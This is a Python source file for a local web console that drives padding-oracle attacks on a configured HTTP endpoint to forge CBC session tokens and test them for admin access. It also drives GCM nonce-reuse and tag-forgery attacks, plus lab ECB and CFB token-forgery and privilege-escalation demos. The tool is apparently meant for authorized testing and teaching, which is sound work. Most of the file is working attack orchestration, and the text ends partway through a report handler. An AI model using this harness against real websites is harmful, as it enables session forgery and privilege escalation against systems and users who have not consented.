"""Local web interface for the CBC padding-oracle demo.

The server binds to ``127.0.0.1`` only and serves a single-page console. Attack
jobs run in a background thread so the page can poll live progress. Nothing is
sent anywhere except the target configured in ``oracle.json``.

Authorization is required twice: the page asks for a confirmation checkbox, and
the API rejects any job request without ``"authorized": true`` in its JSON body.

Only use this against systems you own or have explicit written permission to
test.
"""

from __future__ import annotations

import argparse
import base64
import binascii
import json
import mimetypes
import os
import threading
import time
import webbrowser
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.parse import parse_qs, urlsplit
from urllib.request import Request, urlopen

from modecrypt.attacks.cbc.http_oracle import (
    HttpOracleConfig,
    HttpPaddingOracle,
    OracleRequestError,
)
from modecrypt.attacks.cbc.oracle_detector import detect_padding_oracle
from modecrypt.attacks.cbc.padding_oracle import PaddingOracleAttack
from modecrypt.attacks.gcm import runner as gcm_runner
from modecrypt.attacks.gcm.gcm import GcmMessage
from modecrypt.attacks.gcm.http_oracle import (
    GcmOracleConfig,
    GcmRequestError,
    HttpGcmOracle,
)

UI_DIR = Path(__file__).resolve().parent / "webui"
MAX_PAYLOAD_BYTES = 512
MAX_WORKERS = 64
MAX_SEARCH_ATTEMPTS = 20_000
MAX_LOG_LINES = 400


@dataclass
class Settings:
    """Files the web console reads from and writes to."""

    oracle_path: Path = Path("oracle.json")
    report_path: Path = Path("cbc-attack-report.json")
    gcm_oracle_path: Path = Path("gcm-oracle.json")
    gcm_report_path: Path = Path("gcm-attack-report.json")


@dataclass
class Job:
    """Progress and result of one probe or forge request."""

    kind: str
    state: str = "running"
    phase: str = "starting"
    message: str = "Starting..."
    done: int = 0
    total: int = 0
    probes: int = 0
    logs: list[str] = field(default_factory=list)
    result: dict[str, object] | None = None
    error: str | None = None
    started_at: float = field(default_factory=time.time)
    finished_at: float | None = None

    def log(self, message: str) -> None:
        stamp = time.strftime("%H:%M:%S")
        self.logs.append(f"[{stamp}] {message}")
        if len(self.logs) > MAX_LOG_LINES:
            del self.logs[: len(self.logs) - MAX_LOG_LINES]

    def snapshot(self) -> dict[str, object]:
        finished = self.finished_at or time.time()
        return {
            "kind": self.kind,
            "state": self.state,
            "phase": self.phase,
            "message": self.message,
            "done": self.done,
            "total": self.total,
            "probes": self.probes,
            "logs": list(self.logs),
            "result": self.result,
            "error": self.error,
            "elapsed": round(finished - self.started_at, 1),
        }


_job_lock = threading.Lock()
_job: Job | None = None


def _start_job(kind: str, request: dict[str, object]) -> Job:
    global _job
    with _job_lock:
        if _job is not None and _job.state == "running":
            raise RuntimeError("a job is already running")
        job = Job(kind=kind)
        _job = job
    threading.Thread(target=_run_job, args=(job, request), daemon=True).start()
    return job


def _run_job(job: Job, request: dict[str, object]) -> None:
    try:
        if job.kind == "probe":
            _run_probe(job, request)
        elif job.kind == "forge":
            _run_forge(job, request)
        elif job.kind == "gcm_auth":
            _run_gcm_auth(job, request)
        elif job.kind == "gcm_nonce_reuse":
            _run_gcm_nonce_reuse(job, request)
        elif job.kind == "gcm_forge":
            _run_gcm_forge(job, request)
        else:
            raise ValueError(f"unknown job kind: {job.kind}")
    except Exception as error:  # noqa: BLE001 - surfaced to the page
        job.state = "error"
        job.error = str(error)
        job.log(f"Error: {error}")
    finally:
        if job.state == "running":
            job.state = "done"
        job.finished_at = time.time()


def _run_probe(job: Job, request: dict[str, object]) -> None:
    settings = _current_settings()
    config = _config_from_request(settings, request)
    oracle = HttpPaddingOracle(config, authorized=True)

    job.log(f"Oracle endpoint: {config.url}")
    token_text = str(request.get("token") or "").strip()
    job.phase = "searching"
    job.total = MAX_SEARCH_ATTEMPTS
    try:
        if token_text:
            sample = _decode_token(token_text, config.token_encoding)
            if len(sample) < 2 * 16 or len(sample) % 16:
                raise ValueError(
                    "token must be at least two 16-byte blocks and a multiple of 16"
                )
            job.message = "Using the supplied token..."
            job.log("Using the supplied token")
        else:
            job.message = "Looking for a token with valid padding..."
            sample = _find_valid_token(oracle, job)
            job.log(f"Found a valid-padding token after {oracle.probes} probes")
        job.phase = "detecting"
        job.message = "Comparing valid and malformed padding responses..."
        detection = detect_padding_oracle(oracle.observe, sample, attempts=2)
    except OracleRequestError as error:
        raise RuntimeError(str(error)) from error

    job.probes = oracle.probes
    job.result = {
        "verdict": detection.verdict,
        "is_oracle": detection.is_padding_oracle,
        "probes": detection.probes,
        "evidence": list(detection.evidence),
        "sample_token": sample.hex(),
        "token_encoding": config.token_encoding,
        "website": _website_of(config.url),
    }
    job.message = f"Verdict: {detection.verdict}"
    job.log(f"Verdict: {detection.verdict}")
    for line in detection.evidence:
        job.log(line)


def _find_valid_token(oracle: HttpPaddingOracle, job: Job) -> bytes:
    workers = 8
    batch = workers * 2
    checked = 0
    executor = ThreadPoolExecutor(max_workers=workers)
    try:
        while checked < MAX_SEARCH_ATTEMPTS:
            tokens = [os.urandom(32) for _ in range(batch)]
            futures = {
                executor.submit(oracle.observe, token): token for token in tokens
            }
            found: bytes | None = None
            for future in as_completed(futures):
                checked += 1
                job.done = min(checked, MAX_SEARCH_ATTEMPTS)
                job.probes = oracle.probes
                job.message = f"Checked {checked} candidate tokens..."
                if future.result().accepted:
                    found = futures[future]
                    break
            if found is not None:
                return found
    finally:
        executor.shutdown(wait=False, cancel_futures=True)
    raise RuntimeError(
        "could not find a token with valid padding; paste a healthy token instead"
    )


def _run_forge(job: Job, request: dict[str, object]) -> None:
    settings = _current_settings()
    config = _config_from_request(settings, request)

    payload_text = str(request.get("payload", "")).strip()
    if not payload_text:
        raise ValueError("payload must not be empty")
    raw = payload_text.encode("utf-8")
    if len(raw) > MAX_PAYLOAD_BYTES:
        raise ValueError(f"payload must be at most {MAX_PAYLOAD_BYTES} bytes")

    workers = _clamp_workers(request.get("workers"))
    cookie_name = str(request.get("cookie_name") or "vault_session").strip()
    if not cookie_name:
        raise ValueError("cookie name must not be empty")

    website = _website_of(config.url)
    verify_url = str(request.get("verify_url") or "").strip() or (
        f"{website}/dashboard"
    )
    marker = str(request.get("verify_marker") or "").strip() or None
    verify_status = _positive_int(request.get("verify_status"), default=200)
    objective = str(request.get("objective") or "").strip() or (
        "Regular user performs the admin-only action"
    )

    job.log(f"Oracle endpoint: {config.url}")
    job.log(f"Payload: {payload_text!r}")
    job.log(f"Workers: {workers}")

    oracle = HttpPaddingOracle(config, authorized=True)

    def on_progress(done: int, total: int) -> None:
        job.done = done
        job.total = total
        job.probes = attack.probes
        job.message = f"Recovering plaintext byte {done} of {total}..."

    job.phase = "forging"
    job.message = "Forging the token with CBC-R..."
    attack = PaddingOracleAttack(oracle, workers=workers, progress=on_progress)

    try:
        forged = attack.encrypt_token(raw, pad=True)
        job.log(f"Forged {len(forged)}-byte token after {attack.probes} probes")

        job.phase = "checking"
        job.message = "Submitting the forged token to the oracle endpoint..."
        oracle_status, oracle_body = oracle.fetch(forged)
    except OracleRequestError as error:
        raise RuntimeError(str(error)) from error

    oracle_text = oracle_body.decode("utf-8", errors="replace").strip()
    job.log(f"Oracle endpoint returned HTTP {oracle_status}")

    evidence = [
        f"forged {len(forged)}-byte token from a {len(raw)}-byte payload",
        f"oracle endpoint returned HTTP {oracle_status}",
    ]
    if oracle_text:
        evidence.append(f"oracle response: {oracle_text[:300]}")

    verify_code: int | None = None
    marker_found: bool | None = None
    verified: bool | None
    job.phase = "verifying"
    job.message = f"Requesting {verify_url} with the forged cookie..."
    try:
        verify_code, verify_body = _get_with_cookie(
            verify_url,
            cookie_name,
            forged.hex(),
            timeout=config.timeout,
        )
        verify_text = verify_body.decode("utf-8", errors="replace")
        marker_found = marker is None or marker in verify_text
        verified = verify_code == verify_status and marker_found
        evidence.append(f"verify URL returned HTTP {verify_code}")
        evidence.append(
            f"verify marker {'found' if marker_found else 'not found'}"
        )
        job.log(f"Verify URL returned HTTP {verify_code}")
    except (OSError, ValueError) as error:
        verified = None
        evidence.append(f"verify request failed: {error}")
        job.log(f"Verify request failed: {error}")

    if verified is True:
        outcome = "SUCCESS"
    elif verified is False:
        outcome = "FAILED"
    else:
        outcome = "UNVERIFIED"

    report = {
        "website": website,
        "item": "Session token",
        "mode": "CBC",
        "objective": objective,
        "payload": payload_text,
        "forged_token": forged.hex(),
        "observed_evidence": evidence,
        "outcome": outcome,
    }
    report_path = settings.report_path
    _write_report(report_path, report)
    job.log(f"Report written to {report_path.resolve()}")

    job.result = {
        "outcome": outcome,
        "website": website,
        "payload": payload_text,
        "forged_token": forged.hex(),
        "cookie_name": cookie_name,
        "oracle_status": oracle_status,
        "verify_status": verify_code,
        "verify_url": verify_url,
        "marker_found": marker_found,
        "evidence": evidence,
        "report_path": str(report_path.resolve()),
        "probes": attack.probes,
    }
    job.message = f"Outcome: {outcome}"
    job.log(f"Outcome: {outcome}")


def _lab_int(value: object, *, name: str, default: int | None = None) -> int:
    if value is None or value == "":
        if default is None:
            raise ValueError(f"{name} is required")
        return default
    if isinstance(value, bool):
        raise ValueError(f"{name} must be an integer")
    if isinstance(value, int):
        return value
    text = str(value).strip()
    try:
        return int(text, 0)
    except ValueError:
        try:
            return int(text, 10)
        except ValueError as error:
            raise ValueError(f"{name} must be an integer") from error


def _ecb_detect(data: dict[str, object]) -> dict[str, object]:
    from modecrypt.attacks.ecb.detect import best_candidate, classify, detect_ecb

    raw = data.get("ciphertext_hex", data.get("hex"))
    if not isinstance(raw, str) or not raw.strip():
        raise ValueError("enter a ciphertext as hex")
    cleaned = "".join(raw.split())
    if cleaned[:2].lower() == "0x":
        cleaned = cleaned[2:]
    try:
        ciphertext = bytes.fromhex(cleaned)
    except ValueError as error:
        raise ValueError("ciphertext must be valid hex") from error
    if not ciphertext:
        raise ValueError("ciphertext must not be empty")

    results = detect_ecb(ciphertext)
    best = best_candidate(results)
    chosen = best if best is not None else (results[0] if results else None)
    objective = "Identify ECB mode from repeated ciphertext blocks"

    if chosen is None:
        return {
            "mode": "ECB",
            "action": "detect",
            "outcome": "UNVERIFIED",
            "objective": objective,
            "evidence": [
                "ciphertext length is not a multiple of a common block size (16 or 8)"
            ],
            "details": {"verdict": "INCONCLUSIVE", "all_results": []},
        }

    verdict = classify(chosen)
    outcome = "SUCCESS" if best is not None else "UNVERIFIED"
    evidence = [
        f"{chosen['duplicate_blocks']} duplicate of {chosen['total_blocks']} "
        f"blocks at block size {chosen['block_size']} "
        f"(score {chosen['score']:.3f})"
    ]
    if best is None:
        evidence.append("no repeated blocks observed; this does not rule out ECB")
    return {
        "mode": "ECB",
        "action": "detect",
        "outcome": outcome,
        "objective": objective,
        "evidence": evidence,
        "details": {
            "block_size": chosen["block_size"],
            "total_blocks": chosen["total_blocks"],
            "duplicate_blocks": chosen["duplicate_blocks"],
            "score": chosen["score"],
            "repeated": chosen["repeated"],
            "verdict": verdict,
            "all_results": results,
        },
    }


def _ecb_recover(data: dict[str, object]) -> dict[str, object]:
    from modecrypt.attacks.ecb.byte_at_a_time import (
        find_block_size_and_extra_len,
        find_prefix_len,
        recover_secret,
    )
    from modecrypt.attacks.ecb.cli import DEFAULT_RECOVER_SECRET
    from modecrypt.attacks.ecb.oracle import ECBOracle, PrefixedECBOracle

    secret_text = data.get("secret")
    if secret_text is None:
        secret_text = DEFAULT_RECOVER_SECRET
    if not isinstance(secret_text, str) or not secret_text:
        raise ValueError("secret must be a non-empty string")
    raw = secret_text.encode("utf-8")
    if len(raw) > 256:
        raise ValueError("secret must be at most 256 bytes")
    prefixed = bool(data.get("prefixed"))

    if prefixed:
        oracle = PrefixedECBOracle(raw)
        block_size, extra_len = find_block_size_and_extra_len(oracle)
        prefix_len = find_prefix_len(oracle, block_size)
        recovered = recover_secret(oracle, prefix_len=prefix_len)
        oracle_name = "PrefixedECBOracle (random prefix)"
    else:
        oracle = ECBOracle(raw)
        block_size, extra_len = find_block_size_and_extra_len(oracle)
        prefix_len = None
        recovered = recover_secret(oracle)
        oracle_name = "ECBOracle"

    match = recovered == raw
    evidence = [
        f"oracle: {oracle_name}",
        f"detected block size: {block_size}",
        f"recovered {len(recovered)} bytes; match={match}",
    ]
    if prefix_len is not None:
        evidence.insert(1, f"detected prefix length: {prefix_len}")
    details: dict[str, object] = {
        "oracle": oracle_name,
        "block_size": block_size,
        "extra_len": extra_len,
        "prefix_len": prefix_len,
        "secret": secret_text,
        "recovered": recovered.decode("utf-8", errors="replace"),
        "recovered_hex": recovered.hex(),
        "match": match,
    }
    return {
        "mode": "ECB",
        "action": "recover",
        "outcome": "SUCCESS" if match else "FAILED",
        "objective": "Recover the secret an ECB oracle appends after attacker input",
        "evidence": evidence,
        "details": details,
    }


def _ecb_forge(data: dict[str, object]) -> dict[str, object]:
    from modecrypt.attacks.ecb.copy_and_paste import forge_role_profile
    from modecrypt.attacks.ecb.oracle import ProfileOracle

    target_role = str(data.get("target_role") or "admin").strip()
    if not target_role or len(target_role) > 64:
        raise ValueError("target role must be between 1 and 64 characters")

    oracle = ProfileOracle()
    forged = forge_role_profile(oracle, target_role=target_role)
    fields = oracle.parse_role(forged)
    role_ok = fields.get("role") == target_role
    evidence = [
        f"forged a {len(forged)}-byte ECB token ({len(forged) // 16} blocks)",
        f"decoded fields: {fields}",
        f"role is {target_role!r}: {role_ok}",
    ]
    return {
        "mode": "ECB",
        "action": "forge",
        "outcome": "SUCCESS" if role_ok else "FAILED",
        "objective": f"Escalate a normal user profile to role={target_role}",
        "evidence": evidence,
        "details": {
            "target_role": target_role,
            "forged_token": forged.hex(),
            "forged_len": len(forged),
            "fields": fields,
            "role_is_target": role_ok,
        },
    }


def _cfb_forge(data: dict[str, object]) -> dict[str, object]:
    from modecrypt.attacks.cfb.attack import forge_admin
    from modecrypt.attacks.cfb.oracle import CFBTokenOracle

    username = str(data.get("username") or "guest").strip()
    if not username or len(username) > 64:
        raise ValueError("username must be between 1 and 64 characters")

    oracle = CFBTokenOracle()
    original = oracle.make_token(username)
    forged = forge_admin(original)
    fields_before = oracle.fields(original)
    fields_after = oracle.fields(forged)
    admin_before = oracle.is_admin(original)
    admin_after = oracle.is_admin(forged)
    works = (
        admin_after
        and not admin_before
        and fields_after.get("user") == fields_before.get("user")
    )
    evidence = [
        f"original token fields: {fields_before} (admin={admin_before})",
        f"forged token fields: {fields_after} (admin={admin_after})",
        "bit flip changed the last ciphertext byte from '0' to '1'",
        f"admin access escalated: {works}",
    ]
    return {
        "mode": "CFB",
        "action": "forge",
        "outcome": "SUCCESS" if works else "FAILED",
        "objective": "Escalate a CFB session token from admin=0 to admin=1",
        "evidence": evidence,
        "details": {
            "username": username,
            "original_token": original.hex(),
            "forged_token": forged.hex(),
            "fields_before": fields_before,
            "fields_after": fields_after,
            "admin_before": admin_before,
            "admin_after": admin_after,
        },
    }


def _cfb_analyze(data: dict[str, object]) -> dict[str, object]:
    from modecrypt.attacks.cfb.analyze import analyze_bit_flip, classify

    plaintext = data.get("plaintext")
    if plaintext is None:
        plaintext = "A" * 16 + "B" * 16 + "C" * 16
    if not isinstance(plaintext, str) or not plaintext:
        raise ValueError("plaintext must be a non-empty string")
    raw = plaintext.encode("utf-8")
    if len(raw) > 4096:
        raise ValueError("plaintext must be at most 4096 bytes")
    flip_index = _lab_int(data.get("flip_index"), name="flip_index", default=2)
    xor_mask = _lab_int(data.get("xor_mask"), name="xor_mask", default=0x01)
    if not 0 <= flip_index < len(raw):
        raise ValueError(
            f"flip_index must be between 0 and {len(raw) - 1} for this plaintext"
        )
    if not 0 <= xor_mask <= 255:
        raise ValueError("xor_mask must be between 0 and 255")

    result = analyze_bit_flip(raw, flip_index, xor_mask)
    verdict = classify(result)
    outcome = "SUCCESS" if result["targeted_change"] else "FAILED"
    evidence = [
        verdict,
        f"flipped byte {flip_index}: {raw[flip_index]!r} -> {raw[flip_index] ^ xor_mask!r}",
        f"changed plaintext bytes: {len(result['changed_indices'])}",
    ]
    return {
        "mode": "CFB",
        "action": "analyze",
        "outcome": outcome,
        "objective": "Observe CFB malleability after flipping one ciphertext bit",
        "evidence": evidence,
        "details": {
            **result,
            "verdict": verdict,
            "plaintext_len": len(raw),
            "xor_mask": xor_mask,
        },
    }


def _cfb_auth(data: dict[str, object]) -> dict[str, object]:
    from modecrypt.attacks.cfb.oracle import (
        MAC_LEN,
        AuthenticatedCFBTokenOracle,
    )

    username = str(data.get("username") or "guest").strip()
    if not username or len(username) > 64:
        raise ValueError("username must be between 1 and 64 characters")

    oracle = AuthenticatedCFBTokenOracle()
    blob = oracle.make_token(username)
    body_end = len(blob) - MAC_LEN
    tampered = bytearray(blob)
    tampered[body_end - 1] ^= ord("0") ^ ord("1")
    rejected = False
    error_text = ""
    try:
        oracle.is_admin(bytes(tampered))
    except ValueError as error:
        rejected = True
        error_text = str(error)

    evidence = [
        f"original token is admin: {oracle.is_admin(blob)}",
        (
            f"tampered token rejected: {error_text}"
            if rejected
            else "tampered token ACCEPTED (unexpected)"
        ),
    ]
    return {
        "mode": "CFB",
        "action": "auth",
        "outcome": "SUCCESS" if rejected else "FAILED",
        "objective": "Verify that an HMAC-protected CFB token rejects tampering",
        "evidence": evidence,
        "details": {
            "username": username,
            "rejected": rejected,
            "error": error_text,
            "mac_len": MAC_LEN,
            "original_token": blob.hex(),
            "tampered_token": bytes(tampered).hex(),
        },
    }


_LAB_ACTIONS = {
    "/api/ecb/detect": _ecb_detect,
    "/api/ecb/recover": _ecb_recover,
    "/api/ecb/forge": _ecb_forge,
    "/api/cfb/forge": _cfb_forge,
    "/api/cfb/analyze": _cfb_analyze,
    "/api/cfb/auth": _cfb_auth,
}


def _load_config(settings: Settings) -> HttpOracleConfig:
    path = settings.oracle_path
    if not path.is_file():
        raise FileNotFoundError(f"oracle config not found: {path.resolve()}")
    return HttpOracleConfig.from_json_file(path)


_ORACLE_FIELDS = {
    "url",
    "method",
    "headers",
    "token_location",
    "token_name",
    "token_encoding",
    "body_template",
    "accepted_status",
    "accepted_markers",
    "rejected_markers",
    "timeout",
    "delay",
    "retries",
    "retry_backoff",
}


def _config_from_request(
    settings: Settings,
    request: dict[str, object],
) -> HttpOracleConfig:
    """Build the oracle config from ``oracle.json`` plus browser overrides."""
    overrides = request.get("oracle")
    if overrides is None:
        return _load_config(settings)
    if not isinstance(overrides, dict):
        raise ValueError("oracle settings must be a JSON object")

    unknown = set(overrides) - _ORACLE_FIELDS
    if unknown:
        raise ValueError(f"unknown oracle settings: {', '.join(sorted(unknown))}")

    base: dict[str, object] = {}
    if settings.oracle_path.is_file():
        raw = json.loads(settings.oracle_path.read_text(encoding="utf-8"))
        if isinstance(raw, dict):
            base = raw

    merged = {**base, **overrides}
    if not merged.get("url"):
        raise ValueError("oracle endpoint URL is required")
    return HttpOracleConfig.from_mapping(merged)


def _write_report(path: Path, report: dict[str, object]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")


_GCM_ORACLE_FIELDS = {
    "url",
    "method",
    "encoding",
    "nonce_field",
    "ciphertext_field",
    "tag_field",
    "aad_field",
    "headers",
    "accepted_status",
    "timeout",
    "retries",
    "retry_backoff",
    "sample_url",
}


def _load_gcm_config(settings: Settings) -> GcmOracleConfig:
    path = settings.gcm_oracle_path
    if not path.is_file():
        raise FileNotFoundError(f"GCM oracle config not found: {path.resolve()}")
    return GcmOracleConfig.from_json_file(path)


def _gcm_config_from_request(
    settings: Settings,
    request: dict[str, object],
) -> GcmOracleConfig:
    """Build the GCM oracle config from ``gcm-oracle.json`` plus overrides."""
    overrides = request.get("oracle")
    if overrides is None:
        return _load_gcm_config(settings)
    if not isinstance(overrides, dict):
        raise ValueError("oracle settings must be a JSON object")
    unknown = set(overrides) - _GCM_ORACLE_FIELDS
    if unknown:
        raise ValueError(f"unknown GCM oracle settings: {', '.join(sorted(unknown))}")

    base: dict[str, object] = {}
    if settings.gcm_oracle_path.is_file():
        raw = json.loads(settings.gcm_oracle_path.read_text(encoding="utf-8"))
        if isinstance(raw, dict):
            base = raw
    merged = {**base, **overrides}
    if not merged.get("url"):
        raise ValueError("oracle endpoint URL is required")
    return GcmOracleConfig.from_mapping(merged)


def _gcm_samples(
    request: dict[str, object], config: GcmOracleConfig
) -> list[GcmMessage]:
    raw = request.get("samples")
    if not isinstance(raw, list):
        raise ValueError("samples must be a list of nonce/ciphertext/tag objects")
    return gcm_runner.samples_from_request(raw, config.encoding)


def _gcm_known_plaintext(
    request: dict[str, object],
) -> tuple[int, bytes] | None:
    index = request.get("known_index")
    if index is None:
        return None
    text = str(request.get("known_plaintext") or "")
    if not text:
        raise ValueError("a known plaintext is required when known_index is set")
    encoding = str(request.get("known_plaintext_encoding") or "text")
    return int(index), gcm_runner.decode_known_plaintext(text, encoding)  # type: ignore[arg-type]


def _finish_gcm_job(
    job: Job, settings: Settings, result: gcm_runner.GcmRunResult
) -> None:
    _write_report(settings.gcm_report_path, result.report())
    job.log(f"Report written to {settings.gcm_report_path.resolve()}")
    job.probes = result.probes
    job.done = 1
    job.total = 1
    job.result = {
        "mode": "GCM",
        "action": result.action,
        "outcome": result.outcome,
        "website": result.website,
        "objective": result.objective,
        "evidence": list(result.evidence),
        "details": result.details,
        "probes": result.probes,
        "report_path": str(settings.gcm_report_path.resolve()),
    }
    job.message = f"Outcome: {result.outcome}"
    job.log(f"Outcome: {result.outcome}")


def _run_gcm_auth(job: Job, request: dict[str, object]) -> None:
    settings = _current_settings()
    config = _gcm_config_from_request(settings, request)
    oracle = HttpGcmOracle(config, authorized=True)
    samples = _gcm_samples(request, config)

    job.log(f"GCM oracle endpoint: {config.url}")
    job.phase = "testing"
    job.message = "Testing whether the endpoint verifies GCM tags..."
    result = gcm_runner.run_auth(oracle, samples[0])
    for line in result.evidence:
        job.log(line)
    _finish_gcm_job(job, settings, result)


def _run_gcm_nonce_reuse(job: Job, request: dict[str, object]) -> None:
    settings = _current_settings()
    config = _gcm_config_from_request(settings, request)
    oracle = HttpGcmOracle(config, authorized=True)
    samples = _gcm_samples(request, config)
    known = _gcm_known_plaintext(request)

    job.log(f"GCM oracle endpoint: {config.url}")
    job.phase = "comparing"
    job.message = "Comparing nonces across the samples..."
    result = gcm_runner.run_nonce_reuse(
        samples,
        known_plaintexts={known[0]: known[1]} if known else None,
        website=gcm_runner.website_of(oracle),
    )
    for line in result.evidence:
        job.log(line)
    _finish_gcm_job(job, settings, result)


def _run_gcm_forge(job: Job, request: dict[str, object]) -> None:
    settings = _current_settings()
    config = _gcm_config_from_request(settings, request)
    oracle = HttpGcmOracle(config, authorized=True)
    samples = _gcm_samples(request, config)
    if len(samples) < 2:
        raise ValueError("forge needs at least two samples with the same nonce")
    known = _gcm_known_plaintext(request)
    payload = str(request.get("payload") or "").strip()

    job.log(f"GCM oracle endpoint: {config.url}")
    job.phase = "forging"
    job.message = "Recovering the GHASH key and forging a tag..."
    result = gcm_runner.run_forge(
        oracle,
        samples[0],
        samples[1],
        payload=payload.encode("utf-8") if payload else None,
        known_plaintext=known[1] if known else None,
        verify_url=str(request.get("verify_url") or "").strip() or None,
        cookie_name=str(request.get("cookie_name") or "gcm_session").strip(),
        verify_marker=str(request.get("verify_marker") or "").strip() or None,
        verify_status=_positive_int(request.get("verify_status"), default=200),
    )
    for line in result.evidence:
        job.log(line)
    _finish_gcm_job(job, settings, result)


def _get_with_cookie(
    url: str,
    cookie_name: str,
    token_hex: str,
    *,
    timeout: float,
) -> tuple[int, bytes]:
    request = Request(
        url,
        headers={
            "Cookie": f"{cookie_name}={token_hex}",
            "User-Agent": "ModeCrypt/0.1 (authorized assessment)",
        },
        method="GET",
    )
    try:
        with urlopen(request, timeout=timeout) as response:
            return response.status, response.read()
    except HTTPError as error:
        return error.code, error.read()
    except URLError as error:
        raise OSError(f"verify request failed: {error.reason}") from error


def _website_of(url: str) -> str:
    parts = urlsplit(url)
    return f"{parts.scheme}://{parts.netloc}"


def _decode_token(value: str, encoding: str) -> bytes:
    value = value.strip()
    try:
        if encoding == "hex":
            return bytes.fromhex(value)
        if encoding == "base64":
            return base64.b64decode(value, validate=True)
        if encoding == "base64url":
            padded = value + "=" * (-len(value) % 4)
            return base64.urlsafe_b64decode(padded)
        return value.encode("latin-1")
    except (ValueError, binascii.Error) as error:
        raise ValueError(f"token is not valid {encoding}: {error}") from error


def _clamp_workers(value: object) -> int:
    try:
        workers = int(value)  # type: ignore[arg-type]
    except (TypeError, ValueError):
        workers = 8
    return max(1, min(workers, MAX_WORKERS))


def _positive_int(value: object, *, default: int) -> int:
    try:
        number = int(value)  # type: ignore[arg-type]
    except (TypeError, ValueError):
        return default
    if number < 100 or number > 599:
        return default
    return number


# The settings used by the single local server.
_settings = Settings()


def _current_settings() -> Settings:
    return _settings


class WebServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, address: tuple[str, int], settings: Settings) -> None:
        self.settings = settings
        super().__init__(address, WebHandler)


class WebHandler(BaseHTTPRequestHandler):
    server_version = "ModeCryptWeb/0.1"
    server: WebServer

    def log_message(self, format_: str, *args: object) -> None:
        """Keep the terminal quiet; the page shows its own activity log."""

    def do_GET(self) -> None:  # noqa: N802
        path = urlsplit(self.path).path
        query = parse_qs(urlsplit(self.path).query)

        if path == "/":
            self._serve_ui("home.html")
            return
        if path in {"/cbc", "/cbc/"}:
            self._serve_ui("index.html")
            return
        if path in {"/gcm", "/gcm/"}:
            self._serve_ui("gcm.html")
            return
        if path in {"/ecb", "/ecb/"}:
            self._serve_ui("ecb.html")
            return
        if path in {"/cfb", "/cfb/"}:
            self._serve_ui("cfb.html")
            return
        if path.startswith("/static/"):
            self._serve_static(path)
            return
        if path == "/api/config":
            self._api_config()
            return
        if path == "/api/gcm/config":
            self._api_gcm_config()
            return
        if path == "/api/status":
            job = _job
            self._send_json(job.snapshot() if job else {"state": "idle"})
            return
        if path == "/api/report":
            self._api_report(download="download" in query)
            return
        if path == "/api/gcm/report":
            self._api_gcm_report(download="download" in query)
            return
        self._send_json({"error": "not found"}, 404)

    def do_POST(self) -> None:  # noqa: N802
        path = urlsplit(self.path).path
        content_type = self.headers.get("Content-Type", "")
        if not content_type.startswith("application/json"):
            self._send_json(
                {"error": "Content-Type must be application/json"}, 415
            )
            return

        try:
            data = self._read_json()
        except ValueError as error:
            self._send_json({"error": str(error)}, 400)
            return

        if data.get("authorized") is not True:
            self._send_json(
                {"error": "authorization confirmation is required"}, 403
            )
            return

        if path in _LAB_ACTIONS:
            try:
                result = _LAB_ACTIONS[path](data)
            except (ImportError, ValueError, TypeError, RuntimeError) as error:
                self._send_json({"error": str(error)}, 400)
                return
            self._send_json(result, 200)
            return

        kinds = {
            "/api/probe": "probe",
            "/api/forge": "forge",
            "/api/gcm/auth": "gcm_auth",
            "/api/gcm/nonce-reuse": "gcm_nonce_reuse",
            "/api/gcm/forge": "gcm_forge",
        }
        if path == "/api/gcm/sample":
            self._api_gcm_sample(data)
            return
        if path not in kinds:
            self._send_json({"error": "not found"}, 404)
            return

        try:
            if path.startswith("/api/gcm/"):
                _gcm_config_from_request(self.server.settings, data)
            else:
                _config_from_request(self.server.settings, data)
        except (OSError, ValueError, TypeError) as error:
            self._send_json({"error": str(error)}, 400)
            return

        kind = kinds[path]
        try:
            _start_job(kind, data)
        except RuntimeError as error:
            self._send_json({"error": str(error)}, 409)
            return
        self._send_json({"started": True, "kind": kind}, 202)

    def _read_json(self) -> dict[str, object]:
        length_text = self.headers.get("Content-Length", "0")
        try:
            length = int(length_text)
        except ValueError as error:
            raise ValueError("invalid Content-Length") from error
        if length <= 0 or length > 1_000_000:
            raise ValueError("request body must be valid JSON")
        try:
            data = json.loads(self.rfile.read(length))
        except json.JSONDecodeError as error:
            raise ValueError("request body must be valid JSON") from error
        if not isinstance(data, dict):
            raise ValueError("request body must be a JSON object")
        return data

    def _api_config(self) -> None:
        settings = self.server.settings
        try:
            config = _load_config(settings)
        except (OSError, ValueError, TypeError) as error:
            self._send_json({"error": str(error)}, 200)
            return
        self._send_json(
            {
                "target": _website_of(config.url),
                "oracle_url": config.url,
                "method": config.method,
                "token_location": config.token_location,
                "token_name": config.token_name,
                "token_encoding": config.token_encoding,
                "body_template": config.body_template or "",
                "accepted_status": list(config.accepted_status),
                "timeout": config.timeout,
                "retries": config.retries,
                "report_path": str(settings.report_path.resolve()),
                "has_report": settings.report_path.is_file(),
            }
        )

    def _api_report(self, *, download: bool) -> None:
        path = self.server.settings.report_path
        if not path.is_file():
            self._send_json({"error": "no report has been generated yet"}, 404)
            return
        body = path.read_bytes()
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        if download:
            self.send_header(
                "Content-Disposition", 'attachment; filename="cbc-attack-report.json"'
            )
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def _api_gcm_config(self) -> None:
        settings = self.server.settings
        try:
            config = _load_gcm_config(settings)
        except (OSError, ValueError, TypeError) as error:
            self._send_json({"error": str(error)}, 200)
            return
        self._send_json(
            {
                "target": _website_of(config.url),
                "oracle_url": config.url,
                "method": config.method,
                "encoding": config.encoding,
                "nonce_field": config.nonce_field,
                "ciphertext_field": config.ciphertext_field,
                "tag_field": config.tag_field,
                "aad_field": config.aad_field,
                "accepted_status": list(config.accepted_status),
                "timeout": config.timeout,
                "retries": config.retries,
                "sample_url": config.sample_url or "",
                "report_path": str(settings.gcm_report_path.resolve()),
                "has_report": settings.gcm_report_path.is_file(),
            }
        )

    def _api_gcm_report(self, *, download: bool) -> None:
        path = self.server.settings.gcm_report_path
        if not path.is_file():
            self._send_json({"error": "no GCM report has been generated yet"}, 404)
            return
        body = path.read_bytes()
        self.send_response(200)
